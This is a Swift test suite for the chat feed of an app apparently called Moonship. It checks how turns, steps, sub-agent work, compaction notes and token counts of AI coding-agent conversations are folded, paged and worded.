import Foundation
import Observation
import Testing

@testable import Moonship
@testable import MoonshipBridge

/// How the feed lays out a conversation (CONTRACT.md §5).
@MainActor @Suite struct ChatFeedRows {
    private func item(_ json: [String: Any]) -> ChatItem { ChatItem(json: json)! }

    private func ids(_ rows: [ChatFeed.Row]) -> [String] { rows.map(\.id) }

    private var finished: [ChatItem] {
        [
            item(["id": "u1", "kind": "user", "at": 1, "text": "Skip idle frames", "state": "sent"]),
            item(["id": "t1", "kind": "turn", "at": 2, "began": 0, "ms": 72000, "end": "done", "files": 4]),
            item(["id": "a", "kind": "text", "at": 3, "turn": "t1", "text": "First"]),
            item(["id": "s", "kind": "step", "at": 4, "turn": "t1", "verb": "read", "state": "done"]),
            item(["id": "b", "kind": "text", "at": 5, "turn": "t1", "text": "Last"]),
        ]
    }

    @Test func aFinishedTurnFoldsToItsHeadItsLastWordsAndItsFiles() {
        let rows = ChatFeed.rows(finished, state: nil, opened: [])
        #expect(ids(rows) == ["u1", "turn-t1", "b", "foot-t1"])
    }

    @Test func whatATurnCameToIsCopiedUnderItsWords() {
        func feet(_ items: [ChatItem]) -> [String] {
            ChatFeed.rows(items, state: nil, opened: []).compactMap { row in
                guard case .foot(_, let words, _, _) = row else { return nil }
                return words?.copied ?? "files alone"
            }
        }
        #expect(feet(finished) == ["Last"])
        func turn(_ more: [String: Any]) -> ChatItem {
            item(["id": "t", "kind": "turn", "at": 1, "began": 0].merging(more) { $1 })
        }
        let words = item(["id": "x", "kind": "text", "at": 2, "turn": "t", "text": "**Yes**, it does."])
        let runs = item(["id": "a", "kind": "step", "at": 3, "turn": "t", "verb": "run", "state": "doing"])
        // As it was written, also where nothing changed; not while it goes on.
        #expect(feet([turn(["ms": 900, "end": "done"]), words]) == ["**Yes**, it does."])
        #expect(feet([turn([:]), words]).isEmpty)
        // Under a step that goes on in the background it would be that step's.
        #expect(feet([turn(["ms": 900, "end": "done"]), words, runs]).isEmpty)
        #expect(feet([turn(["ms": 900, "end": "done", "files": 1]), words, runs]) == ["**Yes**, it does."])
        #expect(feet([turn(["ms": 900, "end": "stopped", "files": 1]), runs]) == ["files alone"])
    }

    @Test func aStepIsCopiedAsItRanButForTheWayIntoItsOwnFolder() {
        let step = ["id": "s", "kind": "step", "verb": "run", "what": "cd /w && make\nmake test"]
        #expect(item(step).copied == "cd /w && make\nmake test")
        #expect(item(step.merging(["short": "make\nmake test"]) { $1 }).copied == "make\nmake test")
        // One that has the way to another repository in its line opens, and is copied, as it ran.
        let there = ["what": #"cd "/w/acme/server" && npm test"#, "short": "cd ../server && npm test"]
        #expect(item(step.merging(there) { $1 }).copied == #"cd "/w/acme/server" && npm test"#)
        // Told by its line alone.
        #expect(item(["id": "s", "kind": "step", "verb": "run", "short": "make"]).copied == "make")
    }

    @Test func howFullAConversationIsStandsInWords() {
        // The simulator speaks Turkish or English.
        func says(_ used: Double, _ of: Double, _ english: String, _ turkish: String) {
            #expect([english, turkish].contains(ChatCount.fullness(used: used, of: of)))
        }
        says(84_000, 1_000_000, "84K of 1M tokens · 8%", "84K / 1M token · %8")
        says(28_400, 512_000, "28K of 512K tokens · 6%", "28K / 512K token · %6")
        says(999_600, 1_500_000, "1M of 1.5M tokens · 67%", "1M / 1,5M token · %67")
        says(900, 200_000, "900 of 200K tokens · 0%", "900 / 200K token · %0")
    }

    @Test func anOpenedTurnShowsEverything() {
        let rows = ChatFeed.rows(finished, state: nil, opened: ["t1"])
        #expect(ids(rows) == ["u1", "turn-t1", "a", "steps-s", "b", "foot-t1"])
    }

    /// "Chats Show". With the messages alone a turn that went well has no
    /// head, but one that was opened keeps it, to be folded again; its steps
    /// are there only where they were asked for.
    @Test func howMuchOfTheWorkShowsIsChosen() {
        func shown(_ shows: ChatShows, _ opened: Set<String> = []) -> [String] {
            ids(ChatFeed.rows(finished, state: nil, opened: opened, shows: shows))
        }
        let whole = ["u1", "turn-t1", "a", "steps-s", "b", "foot-t1"]
        #expect(shown(.hide) == ["u1", "turn-t1", "b", "foot-t1"])
        #expect(shown(.everything) == shown(.hide))
        #expect(shown(.everything, ["t1"]) == whole && shown(.hide, ["t1"]) == whole)
        #expect(shown(.messages) == ["u1", "b", "foot-t1"])
        #expect(shown(.messages, ["t1"]) == ["u1", "turn-t1", "a", "b", "foot-t1"])
        #expect(shown(.messages, ["t1", "steps-t1"]) == whole)
        // What goes on in the background stands under the last words of a
        // turn that is folded, and only in its place in one that is not; with
        // the messages alone only once it was opened from over the field.
        let left = item(["id": "r", "kind": "step", "at": 4, "turn": "t1", "verb": "run", "state": "doing"])
        let work = finished.dropLast() + [left] + finished.suffix(1)
        func steps(_ shows: ChatShows, _ opened: Set<String> = []) -> [String] {
            ids(ChatFeed.rows(Array(work), state: nil, opened: opened, shows: shows)).filter { $0.hasPrefix("steps-") }
        }
        #expect(steps(.hide) == ["steps-r"] && steps(.everything) == ["steps-r"])
        #expect(steps(.everything, ["t1"]) == ["steps-s"])
        #expect(steps(.messages).isEmpty && steps(.messages, ["r"]) == ["steps-r"])
    }

    /// A new workspace of several repositories has a setup of each, before
    /// the first turn: every one stands by itself, as the only one does.
    @Test func eachRepositorysSetupIsALineOfItsOwn() {
        func setup(_ id: String, _ state: String) -> ChatItem {
            item(["id": id, "kind": "step", "at": 1, "verb": "run", "title": "Set up web", "what": "make", "state": state])
        }
        func rows(_ states: [String], _ shows: ChatShows) -> [String] {
            let setups = zip(["setup", "setup-2", "setup-3"], states).map(setup)
            return ChatFeed.rows(setups + finished, state: nil, opened: [], shows: shows).compactMap { row in
                guard case .steps(let id, let folded, let shown, _) = row else { return nil }
                return folded.isEmpty && shown.map(\.id) == [id] ? id : "folded"
            }
        }
        for shows in [ChatShows.hide, .everything] {
            #expect(rows(["done"], shows).prefix(1) == ["setup"])
            #expect(rows(["done", "done", "done"], shows).prefix(3) == ["setup", "setup-2", "setup-3"])
            #expect(rows(["done", "failed"], shows).prefix(2) == ["setup", "setup-2"])
        }
        #expect(rows(["done"], .messages) == rows(["done", "done"], .messages))
    }

    /// Told folded (0.48) a turn has the count it was told, and stands so, whatever was
    /// pressed, until all of it is here.
    @Test func aTurnToldFoldedStandsSoUntilAllOfItIsHere() {
        func shown(
            _ opened: Set<String> = [], _ rest: ChatFeed.Rest? = nil, left: [String: Int] = ["t1": 243],
            shows: ChatShows = .hide
        ) -> [String] {
            ChatFeed.rows(
                finished, state: nil, opened: opened, shows: shows, left: left, rests: rest.map { ["t1": $0] } ?? [:]
            ).map { row in
                switch row {
                case .turn(_, let open, _, let steps, let folds, _):
                    "\(steps) steps" + (open ? ", open" : "") + (folds ? "" : ", nothing to open")
                case .rest(_, let steps, let failed): "\(steps) " + (failed ? "did not come" : "on their way")
                default: row.id
                }
            }
        }
        let folded = ["u1", "243 steps", "b", "foot-t1"]
        #expect(shown() == folded && shown(["t1"]) == folded && shown(shows: .everything) == folded)
        #expect(shown(["t1"], .coming) == ["u1", "243 steps", "243 on their way", "b", "foot-t1"])
        #expect(shown(["t1"], .failed) == ["u1", "243 steps", "243 did not come", "b", "foot-t1"])
        // With the messages alone it has no line until it is opened from elsewhere.
        #expect(shown(shows: .messages) == ["u1", "b", "foot-t1"])
        #expect(shown(["t1"], .coming, shows: .messages) == ["u1", "243 steps", "243 on their way", "b", "foot-t1"])
        #expect(shown(["t1"], left: [:]) == ["u1", "1 steps, open", "a", "steps-s", "b", "foot-t1"])
    }

    /// A press on it asks for the rest, and it opens once that is here; where it did not
    /// come that is said, and it is asked for again.
    @Test func aTurnToldFoldedIsAskedForAsItIsOpened() async throws {
        let talk = try await ScriptedChat()
        defer { talk.end() }
        talk.part = ["from": 1, "more": false, "left": ["t1": 243]]
        talk.begin(with: [
            ["id": "u1", "kind": "user", "text": "Skip idle frames", "state": "sent"],
            ["id": "t1", "kind": "turn", "began": 0, "ms": 72000, "end": "done"],
            ["id": "b", "kind": "text", "at": 9, "turn": "t1", "text": "Last"],
        ])
        try await talk.reach()
        let feed = talk.feed
        #expect(ids(feed.rows) == ["u1", "turn-t1", "b", "foot-t1"] && feed.left == ["t1": 243])
        talk.refuses["page"] = "It could not be read."
        feed.press("t1")
        try await talk.until { feed.rests == ["t1": .failed] }
        #expect(ids(feed.rows) == ["u1", "turn-t1", "rest-t1", "b", "foot-t1"])
        talk.refuses["page"] = nil
        let step = #"{"id":"s","kind":"step","at":4,"turn":"t1","verb":"run","state":"done"}"#
        talk.answers["page"] = #""more":false,"items":["# + step + "]"
        feed.again("t1")
        try await talk.until { feed.left.isEmpty }
        #expect(ids(feed.rows) == ["u1", "turn-t1", "steps-s", "b", "foot-t1"] && feed.rests.isEmpty)
        #expect(talk.asked("page").allSatisfy { $0["turn"] as? String == "t1" })
    }

    /// Where the conversation was compacted folds with the turn that did it, but for one
    /// that did nothing else.
    @Test func aCompactionFoldsWithItsTurn() {
        let compacted = item(["id": "c", "kind": "note", "at": 3.5, "turn": "t1", "of": "compact", "text": "Compacted."])
        let work = finished[..<3] + [compacted] + finished[3...]
        #expect(ids(ChatFeed.rows(Array(work), state: nil, opened: [])) == ["u1", "turn-t1", "b", "foot-t1"])
        #expect(ids(ChatFeed.rows(Array(work), state: nil, opened: ["t1"])).contains("c"))
        let alone = work.filter { $0.kind != "step" }
        #expect(ids(ChatFeed.rows(alone, state: nil, opened: [])) == ["u1", "c", "b", "foot-t1"])
    }

    /// The agent's own words for a step, and what a note says in the agent's own words,
    /// stand as they are.
    @Test func whatTheAgentCallsAStepIsItsLine() {
        let step: [String: Any] = ["id": "s", "kind": "step", "verb": "run", "title": "Ran", "what": "make test"]
        #expect(item(step.merging(["about": " Run the tests\n"]) { $1 }).about == "Run the tests")
        #expect(item(step.merging(["about": "Run the tests"]) { $1 }).copied == "make test")
        #expect(item(step).about == nil && item(step.merging(["about": " "]) { $1 }).about == nil)
        #expect(ChatWords.recap("No such words") == "No such words")
        #expect(ChatWords.recap("Recap: It is not waiting any more.").hasSuffix(": It is not waiting any more."))
    }

    /// A turn at work says for how long over what will fold once it is over, and a
    /// thought has its row once it has words: until then the last line says it.
    @Test func aTurnAtWorkSaysForHowLongOverWhatWillFold() {
        let step: [String: Any] = ["id": "s", "kind": "step", "at": 3, "turn": "t", "verb": "run", "state": "doing"]
        let thought: [String: Any] = ["id": "h", "kind": "thought", "at": 4, "turn": "t", "text": "", "open": true]
        func shown(_ more: [[String: Any]], shows: ChatShows = .everything, now: String? = nil) -> [String] {
            let turn: [String: Any] = ["id": "t", "kind": "turn", "at": 1, "began": 1000]
            let words: [String: Any] = ["id": "x", "kind": "text", "at": 2, "turn": "t", "text": "I look."]
            let state = ChatState(
                json: ["phase": "working"].merging(now.map { ["now": ["text": "Thinking", "item": $0]] } ?? [:]) { $1 })
            return ChatFeed.rows(([turn, words] + more).map(item), state: state, opened: [], shows: shows).map { row in
                if case .turn(_, _, _, _, let says, _) = row { says ? "working" : "" } else { row.id }
            }
        }
        #expect(shown([]) == ["", "x"] && shown([step]) == ["working", "x", "steps-s"])
        #expect(shown([step], shows: .hide) == ["working", "x", "steps-s"])
        #expect(shown([step], shows: .messages) == ["", "x"])
        #expect(shown([thought], now: "h") == ["", "x", "now"] && shown([thought]) == ["", "x", "h"])
        #expect(shown([thought.merging(["text": "Hm."]) { $1 }], now: "h") == ["", "x", "h"])
        #expect(shown([thought.merging(["text": "Hm."]) { $1 }], now: "s") == ["", "x", "now"])
        #expect(shown([thought.merging(["text": "Hm.", "open": false, "ms": 6000]) { $1 }]) == ["working", "x", "h"])
    }

    /// The conversation ends with what the agent does now, once: not where the step it
    /// speaks of, or one that a sub-agent does in that, is the last, nor what stands over
    /// the field.
    @Test func aConversationEndsWithWhatGoesOnOnce() {
        func last(_ state: [String: Any], _ items: [[String: Any]] = [], _ shows: ChatShows = .hide) -> ChatGoing? {
            let turn: [String: Any] = ["id": "t", "kind": "turn", "at": 1, "began": 1000]
            let all = [turn] + items.map { ["turn": "t", "at": 2].merging($0) { $1 } }
            let rows = ChatFeed.rows(all.map(item), state: ChatState(json: state), opened: [], shows: shows)
            guard case .now(let going)? = rows.last else { return nil }
            return going
        }
        func now(_ more: [String: Any]) -> [String: Any] {
            ["phase": "working", "now": ["text": "Mending the list", "since": 9000].merging(more) { $1 }]
        }
        let step: [String: Any] = ["id": "s", "kind": "step", "verb": "agent", "state": "doing"]
        let inner: [String: Any] = ["id": "i", "kind": "step", "verb": "read", "state": "doing", "in": "s"]
        #expect(last(now([:])) == ChatGoing("Mending the list", since: 9000))
        #expect(last(now(["until": 24_500]))?.until == 24_500)
        #expect(last(now(["item": "s"]), [step]) == nil && last(now(["item": "s"]), [step, inner]) == nil)
        #expect(last(now(["item": "s"]), [step], .messages) != nil && last(now([:]), [step]) != nil)
        // For its sub-agents it waits over the field, where they are known.
        #expect(last(now(["agents": 1]), [step]) == nil && last(now(["agents": 1])) != nil)
        // An older program tells neither what it does now nor since when it compacts.
        #expect(last(["phase": "working"]) == nil && last(["phase": "compacting"])?.since == nil)
        #expect(last(["phase": "compacting", "compacting": 5000])?.since == 5000)
        #expect(last(["phase": "quiet", "going": "undo"])?.words == String(localized: "Undoing…"))
        // Until it is tried again it counts down, then for how long it goes on.
        func says(_ at: Double) -> String? {
            ChatClock.words(since: 9000, until: 24_500, at: Date(timeIntervalSince1970: at))
        }
        let left = ChatTime.duration(12_000) ?? ""
        #expect(says(13) == String(localized: "chat.until %@", defaultValue: "in \(left)"))
        #expect(says(25) == ChatTime.duration(16_000))
    }

    /// The list over the field is the one its program names; one of before names none, and
    /// has that of the turn that runs.
    @Test func theListThatStandsIsTheOneTheProgramNames() {
        func list(_ todos: [String: Any]?, ended: Bool = false) -> ChatTodoList? {
            let steps = [
                ["text": "Look", "does": "Looking", "state": "done"], ["text": "Mend", "does": "Mending", "state": "doing"],
                ["text": "Test", "state": "next"],
            ]
            let end: [String: Any] = ended ? ["end": "done", "ms": 9000] : [:]
            return ChatTodoList(
                [
                    item(["id": "t", "kind": "turn", "at": 1, "began": 0].merging(end) { $1 }),
                    item(["id": "p", "kind": "plan", "at": 2, "turn": "t", "steps": steps]),
                ], ChatState(json: ["phase": "working"].merging(todos.map { ["todos": $0] } ?? [:]) { $1 }))
        }
        let before = list(nil)
        #expect(before?.done == 1 && before?.of == 3 && before?.at == 1 && before?.words == "Mending")
        #expect(before?.steps.map(\.words) == ["Look", "Mending", "Test"] && before?.goesOn == true)
        #expect(list(nil, ended: true) == nil)
        let told = list(["item": "p", "done": 2, "of": 3, "at": 2, "text": "Test"], ended: true)
        #expect(told?.words == "Test" && told?.goesOn == false)
        // Its steps are not here: what is told of it stands, and nothing opens.
        #expect(list(["item": "away", "done": 1, "of": 1])?.steps.isEmpty == true)
    }

    /// What the agent does now is said in the phone's words, but for what the agent says
    /// itself.
    @Test func whatTheAgentDoesNowIsSaidInThePhonesWords() {
        let words = ChatWords([
            "Reading": "Okuyor", "Thinking": "Düşünüyor", "Waiting for %@": "%@ bekleniyor",
            "Reading %@": "Okuyor: %@", "%1$@ and %2$@ more": "%1$@ ve %2$@ tane daha",
            "%@ has not stopped yet.": "%@ henüz durmadı.",
            "Stop again presses Esc once more.": "Bir daha Durdur’a basmak Esc’e yeniden basar.",
        ])
        let step: [String: Any] = ["id": "s", "kind": "step", "verb": "read", "title": "Reading", "what": "src/a.rs"]
        let own = item(step.merging(["about": "Waiting for the build"]) { $1 })
        #expect(words.now("Waiting for Claude", step: nil) == "Claude bekleniyor")
        #expect(words.now("Thinking", step: item(["id": "h", "kind": "thought", "open": true])) == "Düşünüyor")
        #expect(words.now("Reading src/a.rs", step: item(step)) == "Okuyor: src/a.rs")
        #expect(words.now("Reading src/a.rs and 2 more", step: item(step)) == "Okuyor: src/a.rs ve 2 tane daha")
        #expect(
            words.now("Codex has not stopped yet. Stop again presses Esc once more.", step: nil)
                == "Codex henüz durmadı. Bir daha Durdur’a basmak Esc’e yeniden basar.")
        // What the agent itself says stays as it is, though the table has words like it.
        #expect(words.now("Waiting for the build", step: own) == "Waiting for the build")
        #expect(words.now("Waiting for the build and 2 more", step: own) == "Waiting for the build ve 2 tane daha")
        #expect(ChatWords([:]).now("Reading src/a.rs", step: item(step)) == "Reading src/a.rs")
    }

    @Test func aTurnCutByAPageWaitsForItsHead() {
        // The page began inside t0: its steps and words, without its head.
        let cut =
            [
                item(["id": "r0", "kind": "step", "at": -2, "turn": "t0", "verb": "read", "state": "done"]),
                item(["id": "w0", "kind": "step", "at": -1, "turn": "t0", "in": "r0", "verb": "run", "state": "done"]),
                item(["id": "x0", "kind": "text", "at": 0, "turn": "t0", "text": "Done"]),
            ] + finished
        #expect(ChatFeed.whole(cut, more: true).map(\.id) == ["u1", "t1", "a", "s", "b"])
        // Nothing older: it is the chat's beginning.
        #expect(ChatFeed.whole(cut, more: false).count == cut.count)
        // A turn longer than all that is held shows as it is.
        #expect(ChatFeed.whole(Array(finished.dropFirst(2)), more: true).count == 3)
    }

    /// What is told while something lies before the part held without a gap,
    /// which begins at `floor`.
    private func parted(
        _ floor: Double, _ items: [ChatItem], opened: Set<String> = [], working: Bool = false, live: Double? = nil
    ) -> [String] {
        let state = working ? ChatState(json: ["phase": "working"]) : nil
        let whole = ChatFeed.whole(items, more: true, floor: floor)
        return ChatFeed.rows(whole, state: state, opened: opened, floor: floor, live: live).map { row in
            switch row {
            case .turn(let turn, _, _, let steps, _, _): "\(turn.id), \(steps) steps"
            case .steps(_, let folded, let shown, _):
                "\(folded.isEmpty ? "" : "\(folded.count) folded ")[\(shown.map(\.id).joined(separator: " "))]"
            default: row.id
            }
        }
    }

    /// Steps `from` to `to` of turn `turn`, each at its number.
    private func steps(_ from: Int, _ to: Int, of turn: String) -> [ChatItem] {
        (from...to).map {
            item(["id": "s\($0)", "kind": "step", "at": $0, "turn": turn, "verb": "run", "state": "done"])
        }
    }

    @Test func aRunningTurnFoldsThoughItsBeginningIsOnItsWayAndNothingStandsOverTheGap() {
        let turn = item(["id": "t1", "kind": "turn", "at": 2, "began": 0])
        // Of before the part only what its rows lie in: neither the message of hours ago
        // nor a step that was looked at stands over it.
        let far = [item(["id": "u", "kind": "user", "at": 1, "text": "Go", "state": "sent"]), turn]
        #expect(
            parted(11, far + steps(5, 5, of: "t1") + steps(11, 20, of: "t1"), working: true) == [
                "t1, 0 steps", "10 folded []",
            ])
        // An agent asked long before still works, and its last step is of now: it is seen
        // to, and what lies between is on its way.
        let agent = item(["id": "a", "kind": "step", "at": 3, "turn": "t1", "verb": "agent", "state": "doing"])
        let own = item(
            ["id": "in", "kind": "step", "at": 12.5, "turn": "t1", "in": "a", "verb": "run", "state": "done"])
        #expect(
            parted(11, [turn, agent] + steps(11, 12, of: "t1") + [own] + steps(13, 20, of: "t1"), working: true) == [
                "t1, 0 steps", "[a in]", "between", "10 folded []",
            ])
    }

    @Test func aTurnWhoseBeginningIsOnItsWaySaysNoCountAndWhereSomethingIsMissing() {
        let turn = item(["id": "t1", "kind": "turn", "at": 2, "began": 0, "ms": 9000, "end": "done", "files": 2])
        let words = item(["id": "w", "kind": "text", "at": 21, "turn": "t1", "text": "It is done"])
        let next = item(["id": "u2", "kind": "user", "at": 22, "text": "Thanks", "state": "sent"])
        let work = steps(11, 20, of: "t1")
        #expect(parted(11, [turn] + work + [words, next]) == ["t1, 0 steps", "between", "w", "foot-t1", "u2"])
        #expect(
            parted(11, [turn] + work + [words, next], opened: ["t1"]) == [
                "t1, 0 steps", "between", "10 folded []", "w", "foot-t1", "u2",
            ])
        // Of one whose steps are all on their way nobody knows that it did nothing but answer.
        #expect(parted(21, [turn, words]) == ["t1, 0 steps", "between", "w", "foot-t1"])
        // One that is here whole says how many, whatever lies before it.
        #expect(parted(2, [turn] + work + [words]) == ["t1, 10 steps", "w", "foot-t1"])
    }

    @Test func ofATurnThatIsNotHereAtAllNothingIsShownUnderOneThatIs() {
        let far = item(["id": "t0", "kind": "turn", "at": 1, "began": 0, "ms": 5000, "end": "done"])
        let server = item([
            "id": "b", "kind": "step", "at": 2, "turn": "t0", "verb": "run", "state": "doing", "background": true,
        ])
        let ask = item(["id": "q", "kind": "ask", "at": 3, "turn": "t0", "of": "choose", "state": "open"])
        let turn = item(["id": "t2", "kind": "turn", "at": 30, "began": 0])
        // The end of the turn before is not shown until its beginning came, and of what was
        // started long before and goes on nothing until its page did: it is only counted.
        // What asks something is, with the turn it lies in.
        #expect(
            parted(
                11, [far, server, ask] + steps(11, 20, of: "t1") + [turn] + steps(31, 31, of: "t2"), working: true)
                == ["t0, 0 steps", "between", "t2, 1 steps", "[s31]"])
        #expect(ChatFeed.whole([ask] + steps(11, 11, of: "t1"), more: true, floor: 11).map(\.id) == ["q", "s11"])
        let now = [turn] + steps(31, 31, of: "t2")
        #expect(ChatFeed.whole([server] + now, more: true, floor: 30).map(\.id) == ["t2", "s31"])
        #expect(parted(1, [far, server] + now, working: true) == ["t0, 1 steps", "[b]", "t2, 1 steps", "[s31]"])
    }

    /// The turn at work is one cell of the list. Of one that ran before the
    /// conversation was here the pages go in over it, as rows of their own.
    @Test func noRunOfStepsGoesOverTheBeginningOfTheCellAtWork() {
        let turn = item(["id": "t1", "kind": "turn", "at": 2, "began": 0])
        let all = [turn] + steps(11, 30, of: "t1")
        #expect(
            parted(11, all, working: true, live: 21) == ["t1, 0 steps", "10 folded []", "10 folded []"])
        let rows = ChatFeed.rows(all, state: nil, opened: [], floor: 11, live: 21)
        #expect(rows.map(\.at) == [2, 11, 21] && rows.map(\.id) == ["turn-t1", "steps-s11", "steps-s21"])
    }

    @Test func aSubAgentsStepsLieUnderItsLineAndItsWordsAreNotTheTurns() {
        let work: (String, Bool) -> [ChatItem] = { state, ended in
            [
                item(
                    ["id": "t", "kind": "turn", "at": 1, "began": 0].merging(ended ? ["ms": 9000, "end": "done"] : [:])
                    { $1 }),
                item(["id": "a", "kind": "step", "at": 2, "turn": "t", "verb": "agent", "state": state]),
                item(["id": "r", "kind": "step", "at": 3, "turn": "t", "in": "a", "verb": "read", "state": "done"]),
                item(["id": "x", "kind": "text", "at": 4, "turn": "t", "text": "It runs."]),
                item(["id": "q", "kind": "step", "at": 5, "turn": "t", "in": "a", "verb": "run", "state": state]),
                item(["id": "y", "kind": "text", "at": 6, "turn": "t", "in": "a", "text": "Two callers."]),
            ]
        }
        func shown(_ rows: [ChatFeed.Row]) -> [String] {
            rows.flatMap { row -> [String] in
                guard case .steps(_, _, let steps, _) = row else { return [row.id] }
                return steps.map(\.id)
            }
        }
        // While it works, the last thing it did; its words never among the main agent's.
        #expect(shown(ChatFeed.rows(work("doing", false), state: nil, opened: [])) == ["turn-t", "a", "q", "x"])
        // The turn is over and it works on in the background: in sight under the turn's last words.
        #expect(shown(ChatFeed.rows(work("doing", true), state: nil, opened: [])) == ["turn-t", "x", "a", "q"])
        // Back: its line is folded away with the turn, and opens to all it did.
        #expect(shown(ChatFeed.rows(work("done", true), state: nil, opened: [])) == ["turn-t", "x", "foot-t"])
        #expect(
            shown(ChatFeed.rows(work("done", true), state: nil, opened: ["t", "a"])) == [
                "turn-t", "a", "r", "q", "y", "x", "foot-t",
            ])
    }

    /// Asked while the agent works, it is answered between two steps: the
    /// answer stays in sight once the turn is over.
    /// As the window lists them (`work.rs`), and none once no other is at work.
    @Test func theSubAgentsThatEndedBesideOthersComeTheWorstFirstAndThenTheNewest() {
        func step(_ id: String, _ turn: String, _ at: Int, _ state: String, _ more: [String: Any] = [:]) -> ChatItem {
            item(
                ["id": id, "kind": "step", "turn": turn, "at": at, "verb": "agent", "state": state, "what": "Look at \(id)"]
                    .merging(more) { $1 })
        }
        let went = "Its own work in the background goes on."
        var steps = [
            step("old", "t0", 1, "done"), step("a", "t1", 3, "done", ["came": "Two of them fail."]),
            step("b", "t1", 4, "doing"), step("c", "t1", 5, "doing"), step("d", "t2", 7, "stopped"),
            step("e", "t2", 8, "failed", ["came": "You’ve hit your weekly limit"]),
            step("f", "t2", 9, "done", ["came": went, "why": went]), step("g", "t2", 10, "done", ["in": "b"]),
        ]
        let ended = ChatFeed.endedBeside(steps)
        #expect(ended.map(\.id) == ["e", "d", "f", "a"])
        #expect(ended[0].state == "failed" && ChatRunningRow.came(of: ended[0]) == "You’ve hit your weekly limit")
        #expect(ChatRunningRow.came(of: ended[3]) == "Two of them fail.")
        #expect(ChatRunningRow.came(of: ended[1]) == String(localized: "Stopped"))
        #expect(ChatRunningRow.came(of: ended[2]) == ChatWords.sentences(went))
        steps[2] = step("b", "t1", 4, "done")
        steps[3] = step("c", "t1", 5, "done")
        #expect(ChatFeed.endedBeside(steps).isEmpty)
    }

    /// One that is folded away with its turn has that opened as it is shown.
    @Test func aStepOfTheListIsShownInTheChatWithWhatHoldsIt() async throws {
        let talk = try await ScriptedChat()
        defer { talk.end() }
        let turn: [String: Any] = ["id": "t", "kind": "turn", "began": 1]
        func step(_ id: String, _ state: String) -> [String: Any] {
            ["id": id, "kind": "step", "turn": "t", "verb": "agent", "what": "Look at \(id)", "state": state]
        }
        let steps = [step("a", "done"), step("b", "done"), step("c", "doing")]
        talk.working = true
        talk.begin(with: [turn] + steps)
        try await talk.appear()
        let feed = talk.feed
        try await talk.until { feed.items.count == 4 }
        func shown(_ id: String) -> Bool {
            ChatFeed.rows(feed.items, state: feed.state, opened: feed.opened, shows: feed.shows)
                .contains { $0.shows(id) }
        }
        func show(_ id: String) throws { feed.show(try #require(feed.items.first { $0.id == id })) }
        // The three are under one line, which their person has shut: it opens to them.
        #expect(shown("c") && shown("b"))
        feed.opened = ["agents-a-shut"]
        #expect(!shown("c"))
        try show("c")
        #expect(feed.opened.contains("c") && shown("c") && shown("b"))
        talk.working = false
        feed.opened = []
        talk.begin(with: [turn.merging(["ms": 60_000, "end": "done"]) { $1 }] + steps.map { $0.merging(["state": "done"]) { $1 } })
        try await talk.until { feed.items.first?["end"]?.string == "done" }
        #expect(!shown("a"))
        try show("a")
        #expect(feed.opened.contains("t") && shown("a"))
    }

    @Test func whatWasAskedDuringATurnKeepsItsAnswerOnceTheTurnFolds() {
        let said: (String, String) -> ChatItem = { id, kind in
            item(["id": id, "kind": kind, "at": 3, "turn": "t", "text": id, "state": "sent"])
        }
        let step: (String) -> ChatItem = { id in
            item(["id": id, "kind": "step", "at": 3, "turn": "t", "verb": "run", "state": "done"])
        }
        let items = [
            item(["id": "u", "kind": "user", "at": 1, "text": "Go", "state": "sent"]),
            item(["id": "t", "kind": "turn", "at": 2, "began": 0, "ms": 72000, "end": "done"]),
            said("a", "text"), step("s1"), said("q1", "user"), step("s2"), said("b", "text"), said("c", "text"),
            step("s3"), said("q2", "user"), said("q3", "user"), said("d", "text"), step("s4"), said("e", "text"),
        ]
        let rows = ChatFeed.rows(items, state: nil, opened: [])
        #expect(ids(rows) == ["u", "turn-t", "q1", "b", "q2", "q3", "d", "e", "foot-t"])
        // The last words would read as a part of the answer over them: what
        // was done between them is out of sight.
        let apart = rows.compactMap { row -> String? in
            guard case .text(let item, true) = row else { return nil }
            return item.id
        }
        #expect(apart == ["e"])
    }

    @Test func aTurnThatOnlyAnsweredHasNoLineOfItsOwn() {
        let turn: (Int, String) -> [String] = { ms, end in
            ids(
                ChatFeed.rows(
                    [
                        item(["id": "t", "kind": "turn", "at": 1, "began": 0, "ms": 4000, "end": end]),
                        item(["id": "h", "kind": "thought", "at": 2, "turn": "t", "text": "Hm.", "ms": ms]),
                        item(["id": "x", "kind": "text", "at": 3, "turn": "t", "text": "Both are back."]),
                    ], state: nil, opened: []))
        }
        #expect(turn(1200, "done") == ["x", "foot-t"])
        #expect(turn(9000, "done") == ["turn-t", "x", "foot-t"])
        #expect(turn(1200, "stopped") == ["turn-t", "x", "foot-t"])
    }

    /// One that was stopped or failed says so over what it said; there is
    /// something to press only where a folded turn leaves something out.
    @Test func aTurnFoldsOnlyWhatIsOutOfSightThen() {
        func folds(
            _ more: [String: Any]..., end: String = "failed", shows: ChatShows = .hide, opened: Set<String> = []
        ) -> Bool? {
            var all: [[String: Any]] = [["id": "t", "kind": "turn", "at": 1, "began": 0, "ms": 4000, "end": end]]
            all += more.map { ["id": "m", "at": 2, "turn": "t"].merging($0) { $1 } }
            all.append(["id": "x", "kind": "text", "at": 3, "turn": "t", "text": "Half an ans"])
            let rows = ChatFeed.rows(all.map(item), state: nil, opened: opened, shows: shows)
            for case .turn(_, _, _, _, let folds, _) in rows { return folds }
            return nil
        }
        let ran: [String: Any] = ["kind": "step", "verb": "run", "state": "done"]
        let refused = ran.merging(["state": "refused"]) { $1 }
        #expect(folds() == false && folds(ran) == true)
        // What went wrong stays in sight. A thought is hidden with what worked, in an open turn too.
        let thought: [String: Any] = ["kind": "thought", "text": "Hm.", "ms": 9000]
        #expect(folds(refused) == false && folds(thought) == false && folds(thought, shows: .everything) == true)
        // Of the messages alone, how it ended stands there, and a press brings none of its steps.
        for end in ["failed", "stopped"] {
            #expect(folds(refused, end: end, shows: .messages) == false, "\(end)")
            #expect(folds(ran, thought, end: end, shows: .messages) == false, "\(end)")
            #expect(folds(["kind": "text", "text": "First"], end: end, shows: .messages) == true, "\(end)")
        }
        #expect(folds(ran, end: "done", shows: .messages) == nil)
        // Those that were asked for can be folded away again.
        #expect(folds(ran, shows: .messages, opened: ["t", "steps-t"]) == true)
        // What goes on stands under its words, and what is blank nowhere; its list is one of its rows.
        #expect(folds(["kind": "plan"]) == false && folds(ran.merging(["state": "doing"]) { $1 }) == false)
        #expect(folds(["kind": "plan", "steps": [["text": "Look", "state": "done"]]]) == true)
        #expect(folds(["kind": "text", "text": " \n"]) == false && folds(["kind": "text", "text": "First"]) == true)
        // Open or not, it is the same turn.
        #expect(folds(ran, opened: ["t"]) == true && folds(opened: ["t"]) == false)
